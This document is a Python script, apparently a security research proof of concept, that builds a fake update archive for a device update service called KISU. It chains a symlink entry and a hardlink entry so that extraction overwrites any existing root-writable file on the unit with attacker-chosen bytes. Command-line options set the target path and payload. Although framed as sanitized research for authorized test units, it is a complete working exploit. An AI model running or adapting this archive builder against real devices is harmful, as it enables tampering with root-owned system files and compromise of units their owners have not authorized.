#!/usr/bin/env python3
"""Build a KISU SWIP-signature-stage overwrite test archive.

This is the sanitized payload builder for the root-level existing-file
overwrite primitive documented in:

    docs/kisu-root-file-write-2027-01-01.md

It creates a PAX tar named like an official UPD package. The archive is only
useful against an authorized test unit or a unit you own. KISU extracts the
placeholder SWIP entries and then rejects them during XML/schema validation;
this builder does not create a valid signed update.

The target must already exist and be writable by the KISU process. This is an
overwrite primitive, not an arbitrary-file-create primitive.
"""

from __future__ import annotations

import argparse
import io
import os
from pathlib import Path
import re
import sys
import tarfile


UPD_RE = re.compile(r"^upd[0-9]{5}\.bin$", re.IGNORECASE)
STAGE_DIR = "/tmp/kisu"

# The two names intentionally have different 8-hex SWE IDs. KISU's signature
# stage selects one latest SWIP version per SWE ID; using the same ID twice
# would leave only one of the two archive entries in the extraction filter.
SWIP_SYMLINK = "SWIP_00001E40_130_017_033.xml"
SWIP_HARDLINK = "SWIP_00002450_130_017_034.xml"
SWUP_PLACEHOLDER = "SWUP_0000ABCD_130_017_034.bin"


def build_archive(target: str, payload: bytes, output: Path) -> None:
    """Write the PAX tar used to overwrite one existing file."""
    if not target.startswith("/") or "\x00" in target:
        raise ValueError("target must be an absolute path without NUL bytes")
    if not UPD_RE.fullmatch(output.name):
        raise ValueError("output filename must match updNNNNN.bin")

    first_extracted_path = f"{STAGE_DIR}/{SWIP_SYMLINK}"

    with tarfile.open(
        output,
        "w",
        format=tarfile.PAX_FORMAT,
        pax_headers={"comment": "KISU signature-stage overwrite research probe"},
    ) as archive:
        # The tar reader only honours a hardlink entry with a non-zero data
        # size when it identifies the archive as PAX interchange. The global
        # PAX header above is therefore functional, not cosmetic.
        e = tarfile.TarInfo(SWIP_SYMLINK)
        e.type = tarfile.SYMTYPE
        e.linkname = target
        e.mode = 0o777
        e.uid = e.gid = 0
        e.uname = e.gname = "root"
        e.mtime = 0
        archive.addfile(e)

        e = tarfile.TarInfo(SWIP_HARDLINK)
        e.type = tarfile.LNKTYPE
        e.linkname = first_extracted_path
        e.size = len(payload)
        e.mode = 0o644
        e.uid = e.gid = 0
        e.uname = e.gname = "root"
        e.mtime = 0
        archive.addfile(e, io.BytesIO(payload))

        # KISU's package gate rejects a package that has no SWUP-named entry.
        # This placeholder is never a valid update payload and no signature
        # verification is satisfied by it.
        dummy = b"KISU-SIGNATURE-STAGE-SWUP-PLACEHOLDER-NOT-INSTALLABLE\n"
        e = tarfile.TarInfo(SWUP_PLACEHOLDER)
        e.type = tarfile.REGTYPE
        e.size = len(dummy)
        e.mode = 0o644
        e.uid = e.gid = 0
        e.uname = e.gname = "root"
        e.mtime = 0
        archive.addfile(e, io.BytesIO(dummy))


def _parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description=(
            "Build a KISU SWIP-signature-stage archive that overwrites one "
            "existing file on an authorized EntryNav1 test unit."
        )
    )
    parser.add_argument(
        "--target",
        required=True,
        help="absolute path of the existing file to overwrite on the unit",
    )
    payload = parser.add_mutually_exclusive_group(required=True)
    payload.add_argument("--payload", type=Path, help="file providing replacement bytes")
    payload.add_argument(
        "--payload-hex",
        help="replacement bytes as hexadecimal (for example 0486)",
    )
    parser.add_argument(
        "--output",
        type=Path,
        default=Path("UPD99996.bin"),
        help="output UPDxxxxx.bin path (default: UPD99996.bin)",
    )
    return parser.parse_args(argv)


def main(argv: list[str] | None = None) -> int:
    args = _parse_args(argv)
    if args.payload is not None:
        payload = args.payload.read_bytes()
    else:
        try:
            payload = bytes.fromhex(args.payload_hex)
        except ValueError as exc:
            print(f"invalid --payload-hex: {exc}", file=sys.stderr)
            return 2
    try:
        build_archive(args.target, payload, args.output)
    except (OSError, ValueError) as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 1

    print(f"wrote {args.output} ({os.path.getsize(args.output)} bytes)")
    print(f"target existing file: {args.target}")
    print(f"replacement bytes: {len(payload)}")
    print(
        "Expect KISU to reject the placeholder SWIP XML after extraction "
        "and abort. This is not an installable update."
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
